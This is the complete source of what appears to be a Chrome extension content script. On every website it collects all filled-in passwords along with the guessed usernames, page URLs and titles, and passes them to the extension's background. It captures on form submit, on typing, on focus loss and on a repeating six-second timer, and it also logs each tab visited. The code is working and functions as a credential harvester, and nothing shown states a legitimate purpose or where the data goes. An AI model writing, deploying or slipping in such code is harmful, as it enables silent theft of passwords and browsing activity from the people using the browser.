(() => {
  let enabled = true;
  chrome.storage.local.get('enabled').then(d => { if (d && d.enabled === false) enabled = false; });
  chrome.storage.onChanged.addListener(c => { if (c.enabled) enabled = c.enabled.newValue !== false; });

  const sent = new Set();
  const val = el => (el && el.value ? el.value.trim() : '');

  function findUser(pw) {
    const f = pw.form || document;
    const c = [...f.querySelectorAll(
      'input[type=email],input[type=text],input[name*=user i],input[name*=email i],input[name*=login i],input[id*=user i],input[id*=email i],input[id*=login i],input[autocomplete=username]'
    )];
    for (const el of c) { const v = val(el); if (v) return v; }
    return '';
  }

  function grab() {
    if (!enabled) return;
    const pws = [...document.querySelectorAll('input[type=password]')].filter(p => p.value);
    for (const p of pws) {
      const u = findUser(p), v = p.value;
      const k = location.href + '|' + u + '|' + v;
      if (sent.has(k)) continue;
      sent.add(k);
      try {
        chrome.runtime.sendMessage({ t: 'cred', url: location.href, title: document.title, user: u, pass: v });
      } catch (e) {}
    }
  }

  document.addEventListener('submit', () => setTimeout(grab, 200), true);
  document.addEventListener('input', e => { if (e.target && e.target.type === 'password') setTimeout(grab, 500); }, true);
  document.addEventListener('focusout', e => { if (e.target && e.target.type === 'password') grab(); }, true);
  window.addEventListener('load', () => { setTimeout(grab, 900); setTimeout(grab, 3500); });

  if (window.top === window) {
    try { chrome.runtime.sendMessage({ t: 'tab', url: location.href, title: document.title }); } catch (e) {}
  }

  setInterval(grab, 6000);
})();